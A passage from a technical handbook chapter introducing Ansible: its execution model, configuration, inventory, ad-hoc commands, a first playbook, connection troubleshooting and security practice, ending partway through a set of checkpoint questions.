---
id: "ph-iac-01"
title: "Ansible"
sidebar_label: "1. Ansible"
sidebar_position: 1
description: "How Ansible works, inventory and variables, playbooks and idempotency, handlers and error handling, roles, debugging and Vault."
---

# Ansible

## 4.3 Ansible from zero: what it is, how it works, installation and ad-hoc commands

### 1. What Ansible is

Imagine a driver advisory arrives on a Monday morning. Two hundred GPU nodes need the new package, and each one must end up with the same kernel module setting. Logging in by hand to every node is possible, but the first machine you fix will not match the last one you fix, and nobody will remember which was which. Ansible exists to turn that long list of manual steps into one description that every machine is checked against.

Suppose you must make sure every server you own runs the time service, has the right config file and keeps its permissions correct. You could log in and type commands on each one. Or you could describe the state you want and let a tool make the machines match it. Ansible is that tool. It runs **tasks** (calls to **modules**) on **hosts** drawn from an **inventory**, and the tasks are grouped into **plays** inside **playbooks**. A host is one machine, an inventory is the list of machines with their groups, a play is one block that targets a set of hosts, and a playbook is a file that holds one or more plays. You describe the desired state in YAML, for example: package `chrony` is installed, service `chronyd` is enabled and running, and file `/etc/chrony.conf` has this content. The module checks the current state and changes only what differs. It then reports `ok` (already correct), `changed`, `failed`, `skipped` or `unreachable`.

Ansible is **agentless and push-based**. The control node connects over SSH, or over WinRM or PSRP for Windows, or runs locally, or calls APIs for network devices and clouds. It copies a small module to the target, runs it, collects the JSON result and removes the module again. Nothing has to be installed, patched or secured on the targets, so any host you can SSH to is manageable. Puppet, Chef and Salt work differently. Their minions *pull* from a server and need an agent on every machine.

Push means the control node decides when work happens and sends it out. Pull means each machine decides when to ask for work. Push is easier to reason about during an incident, because you know exactly when the change was sent. Pull is better at keeping thousands of machines converging without anyone touching a keyboard. Ansible takes the push side, and it is the reason a single command can reach a rack of GPU nodes at once.

Modules are **declarative**, but playbooks are **procedural**. A module expresses the state it wants. A playbook runs its tasks **top to bottom**, in order, which makes the run easy to follow. That differs from Terraform, which works from a dependency graph. Think of a recipe card, where each step happens after the one above it. Terraform is closer to a parts list with arrows, where the order is worked out from what depends on what.

Ansible is **idempotent by design**. Run a playbook twice and you get the same end state, with no changes on the second run, provided the modules and your tasks are written well. Idempotent comes from the Latin for "same power," and it means that applying the same instruction again has no further effect. A light switch set to "on" is idempotent. A toggle button is not. That property makes it safe to rerun after a partial failure, and it is what lets you use Ansible to correct drift.

Ansible also comes with batteries included. Thousands of modules ship in collections, covering packages, services, users, files, templates, cloud providers, Kubernetes, network devices, databases, containers, BMC and Redfish, and monitoring. Playbooks are plain YAML with Jinja2 templating, so they double as documentation and you can review them in Git. The same tool scales down to a one-liner on a laptop and up to parallel runs over thousands of hosts, using forks, strategies, pull mode, AWX and AAP.

Finally, Ansible is extensible and embeddable. You can write custom modules in any language that emits JSON, and add plugins for inventory, lookups, filters, callbacks and connections. Roles and collections make it easy to share the work. You can also call Ansible straight from a Python service with **`ansible-runner`**: `r = ansible_runner.run(private_data_dir='./playbooks', playbook='playbook.yml'); print(r.status, r.rc, r.stats)`.

The name has a story behind it. An *ansible* is a fictional faster-than-light communication device. Ursula K. Le Guin coined it in *Rocannon's World* (1966). Orson Scott Card later used it in *Ender's Game* (1985) to command fleets of remote ships at once across vast distances. Cofounder Michael DeHaan borrowed that metaphor for controlling many remote servers at the same time.

The **system abstraction** is the reason to prefer modules over shell scripts. Creating a secure directory in a shell script takes three imperative commands: `mkdir -p /etc/skel/.ssh && chown root:root /etc/skel/.ssh && chmod go-wrx /etc/skel/.ssh`. In Ansible, one declarative `file` task does the same job: `path: /etc/skel/.ssh`, `mode: '0700'`, `owner: root`, `group: root`, `state: directory`. It enforces the state in one step. A `package` task works the same way across distributions. Its `name: nginx` abstracts `apt`, `dnf` and `yum` alike, so the same task runs on an Ubuntu node and on a RHEL node without you knowing which package manager sits underneath.

The difference matters most on the second run. The shell version creates the directory again, changes the owner again and reports success every time, whether or not anything was wrong. The `file` task looks at the directory first, changes it only if it differs, and says so. That is the habit to build. Describe the state, and let the module decide whether anything needs to move.

Older systems take a different route. Mark Burgess's **CFEngine**, and Puppet, rely on repeated passes that *converge* toward a consistent state. Ansible runs tasks deterministically, top to bottom, in a single pass across `web1`, `web2` and `web3`. It waits for every host to finish task 1 before starting task 2. That makes multitier orchestration straightforward in a push model. Registering monitoring maintenance windows, draining a web server from the load balancer, migrating the database and upgrading the web servers all run in strict sequence. If you need pull-based execution at massive scale with no central master, `ansible-pull` pulls and runs playbooks straight from a Git repository on each node.

Ansible is not a continuous reconciliation loop. It acts when you run it, unless a scheduler, `ansible-pull` or AAP triggers it. A reconciliation loop is a process that keeps checking and correcting on its own, the way a thermostat does. Ansible is more like a cleaning crew that arrives when called. It is also not a provisioning engine with state, like Terraform. It has no state file and learns the state of a host by inspecting it on every run. Keep complex programming logic out of playbooks and push it into modules instead. A playbook should read like a list of desired facts. If it reads like a program full of loops and conditionals, that logic probably belongs in a module that someone can test.

Vagrant uses different words for the same ideas. It calls hypervisors such as VirtualBox or VMware *providers*, which create virtual *machines* from base images called *boxes*. It calls configuration management tools such as Ansible *provisioners*.

#### Where it fits

Ansible sits alongside several other tools, and each one owns a different job. The table below shows who does what. Read it to decide which tool a given change belongs to.

| Tool | Role | Relationship |
|---|---|---|
| Terraform/OpenTofu | Create cloud/network resources, keeps state | Provision machines; Ansible configures what runs on them (4.17, 4.27) |
| cloud-init | First-boot bootstrap | Seeds SSH keys/users; Ansible does the real configuration |
| Packer | Build images | Uses Ansible as provisioner (4.2) |
| Puppet/Chef/Salt | Agent-based continuous convergence | Alternatives; stronger for constant enforcement, heavier to operate |
| Shell scripts | Glue | Not idempotent, hard to reuse; Ansible modules replace most |
| Kubernetes/Helm/Argo | Workloads on clusters | Ansible installs clusters (Kubespray) and nodes, not the application layer |
| Slurm | Job scheduling | Ansible installs and configures Slurm and its nodes (Part 6) |

The split is simple. Terraform creates the machines, and Ansible decides what runs on them. A common day looks like this. Terraform builds a new pool of GPU VMs with the right network and disks. Cloud-init handles the first boot, with a user and an SSH key. Ansible then installs the driver, sets the kernel parameters and starts the monitoring agent. Each tool does one part of the job, and none of them tries to do all of it.

### 2. How Ansible executes a task

Suppose you run one task against `web1`. The short command you type hides a sequence of steps, and those steps explain most of the behaviour you will see later. The diagram shows them in order.

Read the diagram from top to bottom. The control node does most of the planning and bookkeeping. The target only runs the small module and prints its JSON result.

Walk through the first few lines with a concrete case. You run one task against `web1`. The control node reads the playbook and the inventory, and it fills in the variables. It opens an SSH connection to `web1`, then copies the module across. The module runs on `web1`, looks at the package database, and decides whether anything needs to change. It prints a short JSON answer, such as `"changed": false`. The control node reads that answer, removes the temporary files, and moves to the next task. Nothing was installed on `web1` for Ansible to work, and nothing was left behind after the run.

A few details explain behaviour you will meet soon. Most modules run on the target, using that machine's Python interpreter. You can set it with `ansible_python_interpreter`, and Ansible discovers `/usr/bin/python3` automatically. Minimal images without Python need the `raw` module, or `ansible.builtin.script`, to bootstrap Python first. Otherwise you can set `gather_facts: false`. Network devices usually run their modules on the control node instead, through `connection: local`, `network_cli` or `httpapi`.

Parallelism is the next detail. Each task runs across hosts in parallel, up to `forks`. A fork is one worker process, so `forks = 20` means up to twenty hosts are worked on at the same time. The default is 5, and for fleets you can raise it to 20 to 200. Ansible then waits for every host to finish before it starts the next task. That waiting is the default `linear` strategy. With `strategy: free`, each host proceeds on its own. `serial:` batches hosts instead, which is how rolling updates work (4.14). Choose the strategy by asking what must happen together. A driver upgrade across a rack usually needs `linear` for safety, while a log-cleanup job can run `free` without harm.

Facts come next. Unless you disable them, each play starts with `setup`. It collects host facts such as the distribution, kernel, CPUs, memory, interfaces and mounts into `ansible_facts`. Facts drive conditionals and templates, but collecting them takes time. Every fact is a small probe that runs on every host, so a play against a large fleet can spend more time looking than changing. When you do not need them, use `gather_subset`, fact caching or `gather_facts: false`.

Connection reuse saves round trips. A round trip is one message sent and one reply received, and each one costs time over a network. SSH **ControlMaster** and **ControlPersist** let many commands share one connection, so the handshake happens once instead of once per task. **Pipelining**, set with `pipelining = True`, streams the module over stdin and cuts SSH round trips. It requires `requiretty` to be off in `sudoers`. Together these two settings are the biggest easy speed-ups.

Templating happens on the control node. Task arguments are Jinja2 templates, and the control node evaluates them before anything is sent. Jinja2 is the templating language that fills in `{{ variables }}` inside text. The target therefore never needs Jinja. A small benefit follows from that. The target receives plain values, so a broken template fails on your laptop before any machine is touched.

Here is a small worked example of the strategy. Suppose a task fails on `gpu02` but succeeds on `gpu01` and `gpu03`. Ansible drops `gpu02` from the remaining tasks of the play, and it reports that host as failed in the recap. The other two hosts keep going, but under the default `linear` strategy they wait at the start of the next task until every host has finished the current one. That waiting is why one slow host can hold up a whole run.

Results drive the rest of the run. A module returns `changed`, `failed`, `rc` and its output. `rc` is the return code, the number a program hands back when it exits, where zero usually means success. `register` stores that result in a variable, so a later task can read it. `failed_when` and `changed_when` override Ansible's judgement, and `ignore_errors` lets the run continue past an error. Use those overrides with care. A `changed_when: false` on a task that really changes something hides the change from the recap and from anyone who reads it. Unreachable hosts leave the run, unless you configure it otherwise.

If a run feels slow, start with the two speed-ups above. Then ask whether every play really needs facts. Measure before you tune, because `profile_tasks` will show you which task is actually taking the time.

### 4. Configuration: ansible.cfg

Picture a run that hits the wrong inventory, because a file in another directory was read first. You avoid that by knowing exactly which settings file Ansible reads. The most common surprise is an engineer who runs Ansible from a folder they did not expect, and the tool quietly picks up a different config file from there. Knowing the search order turns that surprise into a quick check.

Ansible reads settings from the first file it finds, and it never merges them. It checks `ANSIBLE_CONFIG` first, then `./ansible.cfg` in the current directory, then `~/.ansible.cfg`, and finally `/etc/ansible/ansible.cfg`. Environment variables and command-line flags override the values in the file. Keep a project-level `ansible.cfg` in the repo root. The config file in the current directory is honoured only if it is not world-writable. A world-writable folder is one that any user on the machine can change, so a file in it cannot be trusted.

```ini
# ansible.cfg
[defaults]
inventory            = inventories/lab/hosts.yml
remote_user          = automation
forks                = 20
host_key_checking    = True
interpreter_python   = auto_silent
gathering            = smart                  ; use cached facts when available
fact_caching         = jsonfile
fact_caching_connection = .ansible_facts
fact_caching_timeout = 3600
roles_path           = roles
collections_path     = collections
retry_files_enabled  = False
stdout_callback      = yaml                   ; readable output (community.general.yaml or default with result_format=yaml)
callbacks_enabled    = timer, profile_tasks   ; show timing per task
timeout              = 30

[privilege_escalation]
become               = False                  ; enable per play/task
become_method        = sudo
become_ask_pass      = False

[ssh_connection]
pipelining           = True
ssh_args             = -o ControlMaster=auto -o ControlPersist=60s -o ServerAliveInterval=30
control_path_dir     = ~/.ansible/cp
```

Read the example as a set of decisions. It names the inventory and the remote user. It sets `forks = 20`, caches facts for 3600 seconds, and turns on pipelining with connection reuse. Each line answers a question you will otherwise ask during a slow or confusing run. For instance, `retry_files_enabled = False` stops Ansible from writing a `.retry` file beside every failed playbook, which is clutter in Git if you forget to ignore it. To see what Ansible actually uses, run `ansible-config dump --only-changed` and `ansible-config list`. The first shows only the settings you changed, and the second lists every setting with its default. Precedence runs from the command line, to environment variables, to the config file, and then to defaults. In shared repositories, keep secrets and personal paths out of `ansible.cfg`, because the file is committed and read by everyone.

#### Privilege escalation (become)

`become: true` runs a task as root through sudo, which is the default. Set `become_user: postgres` to switch to another user instead. `become_method` chooses the tool, such as `sudo`, `su`, `doas`, `pbrun`, and others.

Escalation fails in a few predictable ways. A missing tty shows up as `requiretty`. A tty is a terminal session, and `requiretty` is a sudoers setting that refuses commands run without one. Password prompts appear when you leave out `--ask-become-pass`. An unprivileged `become_user` can run into temp file permission problems. Ansible has to hand files to that user, and if the user cannot read the temporary directory, the module never starts. You can set `allow_world_readable_tmpfiles`, but only if you understand the risk, or you can install `acl`. The `acl` package grants precise access to a file without making it public. Sudo rules may also refuse the module path.

Command-specific `sudoers` allow-lists and restricted shells (`rbash`) do not work with Ansible. Ansible uploads each module to a temporary directory with a random name, such as `~/.ansible/tmp/ansible-tmp-.../AnsiballZ_...py`, and runs Python on that changing path. A static command rule cannot match that path, so `sudo` cannot match it either. This surprises many teams who try to lock the automation account down to three commands. The lockdown breaks the first module that writes a temporary file, and the error can point at the module rather than at the sudoers file.

Instead, grant a dedicated automation group full sudo. Use `%ansible ALL=(ALL) ALL`, or `NOPASSWD: ALL` in `/etc/sudoers.d/ansible`, and validate the file with `visudo -cf`. The `%ansible` form means "every member of the group `ansible`." Adding a person to that group is the decision to give them root on the fleet, so treat group membership as a privileged action.

`NOPASSWD: ALL` is broad: anyone who can log in as that account is root on every host it reaches. It is only reasonable under three conditions. The account is dedicated to automation and used by nothing else. Interactive logins are blocked for it, so only key-based SSH from the control node works, and the private key is protected. Its use is audited, through the controller's job log and the target's `journald`. If you cannot meet those conditions, keep the password prompt with `%ansible ALL=(ALL) ALL` and supply the password through Ansible Vault. Vault is Ansible's built-in encryption for secret values, and it lets the password sit in Git in encrypted form.

Then move change control into Git peer review, staging environments and Ansible Automation Controller RBAC. RBAC means role-based access control, which decides who may run which job. Ansible also logs every executed module and its arguments, such as `ansible-command Invoked with _raw_params=...`, to `/var/log/syslog` or `journald` on the target host. That helps with auditability, because when something changes at 3 AM, you can see exactly which command ran.

Keep root to the minimum. Scope `become` to the tasks that need it, and leave the rest of the play unescalated. A read-only check such as reading a log does not need root, and running it as root only widens the damage if the command misbehaves.

### 5. Inventory basics (preview)

A new GPU node is racked on Monday. Its name goes into the inventory, and from then on every command that targets the `gpu` group reaches it automatically. Think of the inventory as the phone book of your fleet. If a node is missing from it, the node will quietly miss every change you make, and that is a problem you will only notice later.

An inventory lists hosts and groups, in INI or YAML. Section 4.5 covers it in full.

```ini
# inventories/lab/hosts.ini
[gpu]
gpu01 ansible_host=10.0.10.11
gpu02 ansible_host=10.0.10.12

[login]
login01 ansible_host=10.0.10.5

[cluster:children]
gpu
login

[cluster:vars]
ansible_user=automation
ansible_python_interpreter=/usr/bin/python3
```

`cluster:vars` sets the remote user and Python interpreter. Read the file as three nested ideas. Each host has a name and, optionally, an address. A group collects hosts that share a role. A group of groups, written with `:children`, lets one command reach every member at once. Here `cluster` contains `gpu` and `login`, so a play aimed at `cluster` reaches all three machines. Inspect the result with `ansible-inventory --graph`, `ansible-inventory --list` or `ansible-inventory --host gpu01`. The graph view is the one to run first, because it shows the nesting at a glance.

Patterns select hosts. `all` picks everything, `gpu*` matches by name, `gpu:login` is a union, `gpu:&rack1` an intersection and `gpu:!gpu02` an exclusion. A union is "either group," an intersection is "both groups," and an exclusion is "this group without that host." `~gpu0[1-4]` is a regex, and `--limit` narrows a run further. A regex is a compact way to describe a family of names, such as `gpu01` through `gpu04`.

Test patterns before you change a group. List the hosts a pattern matches, using the `--list-hosts` option shown in the playbook section below, and read the list. If the list is longer than you expected, stop there. A pattern that matches the wrong hosts is one of the most common ways a change reaches machines it was never meant for.

### 6. Ad-hoc commands

It is 2 AM, and a training run is stalling. The question is simple: is the driver loaded on every node? An ad-hoc command answers that across the whole fleet in one line, and you do not need to write a playbook first. Once the answer is in, you can decide whether the question deserves a playbook of its own.

Sometimes you need one answer now. An **ad-hoc command** runs a single module on matching hosts, without a playbook. It suits discovery, quick checks and emergencies, and it is the fastest way to learn a module. The syntax is `ansible <pattern> -m <module> -a "<args>" [options]`. Read it left to right, the way you would read a sentence. The pattern says who, the module says what kind of action, the arguments say the details, and the options say how to run it.

```bash
ansible all -m ansible.builtin.ping                                    # SSH + Python reachability test (not ICMP)
ansible gpu -m ansible.builtin.command -a "nvidia-smi -L"             # run a command (no shell features)
ansible gpu -m ansible.builtin.shell   -a "dmesg | grep -i xid | tail -5" # shell features: pipes, redirects, globbing
ansible gpu -b -m ansible.builtin.package -a "name=chrony state=present"   # -b = become (sudo)
ansible gpu -b -m ansible.builtin.service -a "name=chronyd state=started enabled=yes"
ansible gpu -b -m ansible.builtin.copy -a "src=./motd dest=/etc/motd mode=0644"
ansible gpu -m ansible.builtin.setup -a "filter=ansible_distribution*"    # facts
ansible gpu -m ansible.builtin.setup -a "gather_subset=hardware filter=ansible_processor*"
ansible all -m ansible.builtin.file -a "path=/tmp/x state=absent" --check  # dry run
ansible gpu -m ansible.builtin.reboot -b --limit gpu02                    # reboot and wait for return
ansible 'gpu:!gpu02' -m ansible.builtin.command -a "uptime" -f 50 -o       # forks=50, one-line output
ansible gpu -m ansible.builtin.fetch -a "src=/var/log/slurm/slurmd.log dest=./logs/ flat=no"
ansible gpu -B 3600 -P 15 -m ansible.builtin.command -a "long-job.sh"      # async: background 3600s, poll every 15s
```

The examples are a tour of common modules. `ping` tests SSH and Python, not ICMP. `command` runs without a shell, so pipes do not work there, while `shell` accepts them. The `-b` examples use sudo to install, enable and copy. `setup` gathers facts, and `gather_subset` narrows them. `reboot` waits for the host to return, and `fetch` copies a file back to the control node. The `file` example with `--check` is a dry run. The last example uses async: `long-job.sh` runs in the background for 3600 seconds, polled every 15 seconds.

Take the `dmesg` line as a small story. You want the last few kernel messages that mention an Xid error, which is NVIDIA's name for a GPU fault report. The pipe needs a shell, so you use `shell`. Had you used `command`, the pipe characters would have been passed to `dmesg` as plain text and the output would have been an error. That one difference explains most of the module choice in this section.

Some flags are worth memorising. `-i` picks the inventory, `-l/--limit` narrows the hosts and `-u` sets the user. `-b` turns on become, `-K` asks for the become password and `-k` asks for the SSH password. `-f` sets forks, `-o` prints one line per host, and `-v` or `-vvv` adds output. `-vvvv` is for connection debugging. `--check` and `--diff` preview changes, `-e "var=value"` sets a variable and `-t tree` saves output per host. If you only learn three, learn `-l`, `--check` and `-v`. Those three protect you most often.

#### Command, shell, raw and idempotency

`command` runs an executable without a shell, which makes it the safest option. It has no pipes, redirects or environment expansion. It is not idempotent unless you add `creates:` or `removes:`, or a `changed_when` expression. `shell` passes the command through `/bin/sh`, so you need it for pipes and redirects. It is vulnerable to quoting and injection mistakes when variables are untrusted. `raw` sends a plain SSH command with no module and no Python, which suits bootstrapping Python on minimal systems and devices. `script` copies a local script to the target and runs it there. Injection here means a value that you did not write, such as a hostname from a ticket, sneaks in a second command after a semicolon.

Prefer purpose-built modules such as `package`, `service`, `user`, `file`, `lineinfile`, `template`, `sysctl`, `systemd`, `mount` and `cron`. They are idempotent, support check mode and return structured results. A shell one-liner in a playbook always reports `changed`, cannot be dry-run and hides intent. If you cannot avoid one, add `creates` or `removes`, a guard task, or `changed_when` and `failed_when` expressions. A guard task is a small check that runs first and decides whether the risky step should run at all.

#### Idempotency and check mode

Run the same `package` ad-hoc twice. The first run reports `CHANGED`, and the second reports `SUCCESS` with `"changed": false`. That is idempotency in action. The first run did the work, and the second found the work already done and reported exactly that. `--check` simulates changes, and modules that support it report what *would* change. `--diff` shows content differences for templated files. Read the diff the way you would read a tracked change in Git, with removed lines marked on one side and added lines on the other.

Check mode is not a perfect prediction, because tasks that depend on earlier changes, and `command` tasks, may differ. A task that needs a package installed earlier in the run cannot truly run in check mode, because the package does not exist yet. It is still the core of safe fleet operations and drift detection (4.2). Use ad-hoc commands for discovery and quick checks, and move anything you repeat into a playbook.

### 7. Your first playbook

Ad-hoc commands answer questions. A playbook keeps the answer as a rule. Once a baseline is written down, the next engineer who joins the team can read it, run it and get the same result. The file is also the record of what the fleet is supposed to look like.

Suppose every GPU node needs the same baseline: chrony installed and running, and the kernel version reported. A playbook captures that in one file. It is a YAML list of plays, and each play targets hosts and runs tasks.

```yaml
# site.yml
- name: Baseline for GPU nodes
  hosts: gpu
  become: true
  gather_facts: true
  vars:
    ntp_package: chrony
  tasks:
    - name: Ensure chrony is installed
      ansible.builtin.package:
        name: "{{ ntp_package }}"
        state: present

    - name: Ensure chrony is enabled and running
      ansible.builtin.service:
        name: chronyd
        state: started
        enabled: true

    - name: Show kernel version
      ansible.builtin.debug:
        msg: "{{ inventory_hostname }} runs {{ ansible_kernel }} on {{ ansible_distribution }} {{ ansible_distribution_version }}"
```

Run the checks in order. Start with the syntax check, then do a dry run with diffs, then apply the playbook. Run it a second time to confirm that it is idempotent. Each check answers a different question. The syntax check asks whether Ansible can read the file at all. The dry run asks what would change. The real apply makes the change. The second apply asks whether the change stuck. Skipping a step means you learn the answer from the fleet instead of from the terminal.

```bash
ansible-playbook site.yml --syntax-check        # parse only
ansible-playbook site.yml --check --diff        # dry run with diffs
ansible-playbook site.yml                        # apply
ansible-playbook site.yml                        # run again: everything "ok", changed=0 -> idempotent
ansible-playbook site.yml --limit gpu01 -v      # one host, more output
ansible-playbook site.yml --list-tasks --list-hosts
```

Read the recap at the end of each run. It shows, for each host, how many tasks were ok, changed, unreachable, failed, skipped, rescued and ignored. Start from the right side of each line, where the failed and unreachable counts sit. Zero there is what you want. The `changed` count tells you how much work the run actually did, and the `ok` count includes tasks that were already correct.

```text
PLAY RECAP ***********************************************************
gpu01 : ok=4 changed=2 unreachable=0 failed=0 skipped=0 rescued=0 ignored=0
gpu02 : ok=4 changed=2 unreachable=0 failed=0 skipped=0 rescued=0 ignored=0
```

A rerun that shows `changed=0` means you have reached the target. In this recap, the first run changed two things on each host, probably the package install and the service start, and the `debug` task stayed `ok` because it only prints. The full playbook mechanics, including variables, handlers, loops, blocks, error handling and roles, follow in 4.6 to 4.11.

### 8. Troubleshooting connections (first 30 minutes)

Your first run fails on one host, and the error message is the only clue you have. The table matches common symptoms with a likely cause and a check to run. Work through the row that matches your error before you change anything else.

| Symptom | Likely cause | Check |
|---|---|---|
| `UNREACHABLE ... Permission denied (publickey)` | Wrong user/key, key not authorised | `ssh -v user@host`, `ansible -vvvv`, `ansible_user`, `ansible_ssh_private_key_file`, agent loaded (`ssh-add -l`) |
| `Host key verification failed` | New or changed host key | `ssh-keyscan`, fix `known_hosts` (investigate changed keys: could be MITM or a reinstall) |
| `Missing sudo password` / `sudo: a terminal is required` | Passwordless sudo missing / `requiretty` | `-K`, sudoers drop-in, disable `requiretty` for the automation user |
| `/bin/sh: python: not found` or interpreter errors | No Python on target / wrong path | `raw` bootstrap, `ansible_python_interpreter`, `interpreter_python` |
| `Failed to connect to the host via ssh: Connection timed out` | Network/firewall/DNS; wrong `ansible_host` | `ssh`, `nc -vz host 22`, bastion/`ProxyJump` via `ansible_ssh_common_args` |
| Slow runs | Fact gathering, no pipelining/multiplexing, DNS lookups on SSH (`UseDNS`), low forks | `profile_tasks`, `pipelining`, `ControlPersist`, `gathering`, `forks` |
| Module warns about discovered interpreter | Interpreter discovery | Set `interpreter_python=auto_silent` or explicit variable |
| Changes silently skipped | Pattern matched no hosts or `--limit` too narrow | `--list-hosts`, `ansible-inventory --graph` |

Read each row as a question. Which user is Ansible logging in as, and which key does it offer? Does the host name resolve, and does the port answer? Answer those questions before you touch the playbook. The reason is that connection failures happen before any of your tasks run, so no playbook change can fix them. Editing a task to chase a connection error wastes time and can hide the real cause.

A useful habit is to test in layers, from the bottom up. First confirm that the name resolves and the port answers. Then confirm that a plain `ssh` login works with the same user and key. Only after both succeed should you ask Ansible to connect. Each layer that works removes one suspect.

If your targets sit behind a bastion host, which is a single hardened machine that every outside connection must pass through, set `ansible_ssh_common_args: '-o ProxyJump=bastion.example.com'` in group vars. You can also use `~/.ssh/config`, because Ansible honours your SSH config. Clear the connection errors before you debug any playbook logic.

### 9. Security and good practice from day one

A control node that holds a key and passwordless sudo is the most valuable target in the whole fleet, because one login there reaches every host. Treat it that way from the first day rather than after the first incident. The habits below are cheap to adopt early and expensive to retrofit later.

Suppose someone gets into your control node. That machine can log in everywhere, so it deserves the strongest protection in the whole setup. Use ed25519 SSH keys and dedicated automation accounts, and restrict `sudo` to what is needed. Ed25519 is a modern key type that is short, fast and hard to misuse. Give the control node a hardened host, MFA for access, audit logging and no shared accounts. MFA means a second proof of identity, such as a code from a phone, on top of the password or key. For team use, prefer AAP or AWX, or CI runners with credential stores (4.15). A credential store keeps the keys in one locked place with access rules, instead of spreading them across laptops.

Keep host key checking enabled in production. Distribute host keys with `ssh_known_hosts` or with SSH certificates. An SSH certificate is a signed statement from a trusted authority that says "this host key belongs to this machine," so you do not have to trust each key one at a time.

Never commit secrets. Use Ansible Vault or an external secret manager (4.12), and mask sensitive output with `no_log: true`. `no_log` tells Ansible to hide the arguments and results of a task, so a password does not appear in the console or the log. The protection only works on the tasks you mark, so add it to every task that touches a secret.

Always use FQCNs, and pin the versions of ansible-core and your collections. Lint your playbooks with `ansible-lint` and `yamllint`. Linting is an automatic style and safety check, and it catches many small mistakes before a run.

Before you apply a change, run `--check --diff`. Test on a canary host by using `--limit`, and keep each change small. A canary is a single machine that takes the change first, so a mistake is contained to one host. Prefer modules over shell, and make every task idempotent. Keep playbooks and inventories in Git (4.1), and run them from CI for repeatability (4.2). Git gives you the history of what changed and who changed it, and CI gives you a run that does not depend on one person's laptop.

### 11. Common mistakes

Read this list as a set of questions to ask before every run. Which Ansible version is in use? Which hosts does this pattern really match? Has this change been checked in dry-run mode? Most of the mistakes below fail one of those three questions.

Most of these mistakes start with the environment. Installing Ansible into system Python, or relying on whatever the OS packaged, leaves versions unpinned across a team. Missing collections in CI are a similar trap.

Module choice causes the next group. Using `shell` or `command` where a module exists gives you unguarded commands that always report `changed`. Short module names instead of FQCNs are another habit to drop.

Security mistakes are common too. Leaving `host_key_checking = False` on in production is one. Using root SSH logins and shared keys is another. Running everything with `become: true` globally, including file copies from the control node, is a third. Secrets in plain text in inventories, playbooks or logs are a fourth.

Some mistakes make runs slow or misleading. Gathering facts needlessly on large fleets, and leaving `forks` at 5, are common reasons runs drag. Treating `ping` as ICMP is wrong. So is treating a green recap as proof that the service works, because modules verify state, not application behaviour.

Editing `ansible.cfg` in `/etc` makes behaviour differ between laptops and CI. A file under `/etc` is shared by everyone on that machine, and it is invisible to Git, so a change there never reaches a teammate's laptop. Applying to production with no dry run, or applying to `all` instead of a canary limit, skips the safety steps. Check your current setup against this list before the next production run.

Most of these mistakes share one root. The engineer knew the right step and skipped it because the fleet looked healthy and the change looked small. Small changes are where the surprises hide, so the safety steps earn their keep on the boring days.

### 12. Interview angles

Interviewers often start with the basics. Ask yourself, "What does agentless mean? What happens when `ansible-playbook` runs a task?" Your answer should cover SSH, the module payload, the JSON result and the cleanup. A related question compares tools: "Ansible versus Terraform; versus Puppet/Chef/Salt." That answer contrasts procedural push configuration with declarative stateful provisioning and with agent-based convergence.

Idempotency comes up next. "What is idempotency and how do you keep `shell` tasks idempotent?" Point to `creates` and `removes`, to `changed_when`, and to preferring modules.

Scale questions are common. "How would you speed up Ansible on 1,000 hosts?" List the levers: forks, pipelining, ControlPersist, fact caching or disabling it, strategy free, `serial` for safety, mitogen-like alternatives, pull mode, and AAP.

Be ready to explain inventory, play, task, module, role, collection and handler. Expect to answer "How do you secure the control node and credentials?" and "What is an execution environment and why use one?" Finally, "How do you do a dry run and what are its limits?" tests whether you know where check mode falls short. A strong answer names the dependency problem from the check mode discussion earlier in this chapter, and then explains how you would still catch the risk, such as by a canary run on one host. Answers that name a mechanism and its limit tend to land better than answers that only name a tool.

### Checkpoint questions (20)

<details>
<summary>1. What does "agentless" mean in Ansible, and what happens under the hood when `ansible-playbook` executes a task on a Linux host?</summary>

**Agentless** means the target machines do not run a background daemon. Puppet, Chef, and Salt rely on a minion or agent on each machine, but Ansible does not. A Linux target needs only **SSH and Python**, and a network device needs only SSH or an HTTPS API. When a task runs, the work happens in five steps:
1. The control node resolves variables and renders Jinja2 task arguments locally.
2. It opens an SSH connection to the target, or reuses one through `ControlPersist`.
3. It packages the module Python code and arguments into a self-contained **`AnsiballZ`** payload in `~/.ansible/tmp/`. With `pipelining = True`, it streams the payload over `stdin` instead.
4. It runs the payload with the target's Python interpreter, escalating through `sudo` or `become` if you configured them. The payload logs the invocation to `/var/log/syslog` or journald, inspects or updates host state, and prints a **JSON object** (`changed`, `failed`, `rc`, return values) to `stdout`.
5. It deletes the temporary directory and moves on to the next task.
</details>

<details>
<summary>2. Where does the name "Ansible" come from, and how does Ansible's execution model differ from CFEngine/Puppet convergence and Terraform?</summary>

- **Origin of the name:** Ursula K. Le Guin coined the word in *Rocannon's World* (1966), and Orson Scott Card used it in *Ender's Game* (1985). In those books, an *ansible* is a fictional faster-than-light device for commanding many remote ships at once across vast distances. Ansible creator Michael DeHaan borrowed the idea as a metaphor for controlling fleets of servers.
- **Versus CFEngine and Puppet convergence:** Pull-based agent systems rely on eventual convergence across several periodic runs. Ansible is push-based instead. It runs tasks top to bottom in a single run, and it runs each task in parallel across hosts, up to `forks` at a time. It waits for every host to finish before it starts the next task. That makes multi-tier orchestration natural, such as monitoring, then load balancer, then database, then web servers.
- **Versus Terraform:** Terraform keeps a persistent **state file (`terraform.tfstate`)** and builds a declarative dependency DAG to provision cloud and network infrastructure. Ansible has no state file. It discovers live state on every run, and it executes plays procedurally from top to bottom.
</details>

<details>
<summary>3. Contrast `ansible-core`, the `ansible` community package, Collections (FQCN), and Execution Environments (EE).</summary>

- **`ansible-core` (`2.16`, `2.17`, `2.18`):** The core CLI engine. It provides `ansible`, `ansible-playbook`, `ansible-galaxy`, `ansible-inventory`, `ansible-config`, and `ansible-vault`. It also includes the 71 built-in modules in **`ansible.builtin`**.
- **`ansible` (`9.x`, `10.x`):** A "batteries-included" meta-package. It bundles `ansible-core` with about 100 community collections.
- **Collections (`namespace.collection` / `namespace.collection.module`, for example `ansible.posix`, `community.general`, `kubernetes.core`):** Distributable bundles of modules, roles, and plugins. You pin them in `collections/requirements.yml`, and you refer to them by their Fully Qualified Collection Name, such as `ansible.builtin.package`.
- **Execution Environments (EE):** OCI container images built with **`ansible-builder`** and run with **`ansible-navigator`** or AWX/AAP. Each image packages `ansible-core`, collections, Python libraries (`pywinrm`, `docker`), and system binaries into an immutable, reproducible runtime.
</details>

<details>
<summary>4. What is the exact 4-step search order for `ansible.cfg`, why is `./ansible.cfg` ignored in world-writable directories, and how do you inspect active settings ?</summary>

Ansible uses the **first file it finds**. It does *not* merge several files. It checks these locations in order:
